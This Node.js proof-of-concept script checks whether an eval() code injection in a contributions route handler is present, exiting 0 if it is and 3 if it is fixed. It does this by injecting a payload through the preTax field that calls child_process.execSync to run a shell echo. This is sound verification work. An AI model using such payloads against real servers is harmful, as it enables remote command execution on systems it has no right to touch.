// PoC for SonarCloud javascript:S1523 - eval() code injection in
// app/routes/contributions.js (handleContributionsUpdate).
// Loads the REAL handler with its two requires stubbed (no DB/config needed),
// then invokes it with a malicious req.body.preTax. If the injected payload
// executes an OS command, the vuln is reproduced -> exit 0. A fixed handler
// (eval replaced by parseInt) cannot execute it -> exit 3.
const path = require('path');
const Module = require('module');
const TARGET = process.argv[2] || '/work';
const handlerPath = path.join(TARGET, 'app/routes/contributions.js');

const origLoad = Module._load;
Module._load = function (request) {
  if (request.includes('contributions-dao'))
    return { ContributionsDAO: function () { this.update = () => {}; this.getByUserId = () => {}; } };
  if (request.includes('config/config'))
    return { environmentalScripts: [] };
  return origLoad.apply(this, arguments);
};

let ContributionsHandler;
try { ContributionsHandler = require(handlerPath); }
catch (e) { console.log('LOAD-FAIL:' + e.message); process.exit(2); }

const handler = new ContributionsHandler({});
const MARKER = 'NW-RCE-' + Date.now();
global.__NW_RCE = null;
const payload = "global.__NW_RCE = require('child_process').execSync('echo " + MARKER + "').toString().trim()";
const req = { body: { preTax: payload, afterTax: '0', roth: '0' }, session: { userId: 'poc' } };
const res = { render: () => {}, writeHead: () => {}, end: () => {}, status: () => res, send: () => {} };
try { handler.handleContributionsUpdate(req, res, () => {}); } catch (e) {}

if (global.__NW_RCE === MARKER) {
  console.log('VULN-REPRODUCED: OS command executed via eval(req.body.preTax) => ' + global.__NW_RCE);
  process.exit(0);
}
console.log('NOT-REPRODUCED: injected payload did not execute. __NW_RCE=' + global.__NW_RCE);
process.exit(3);
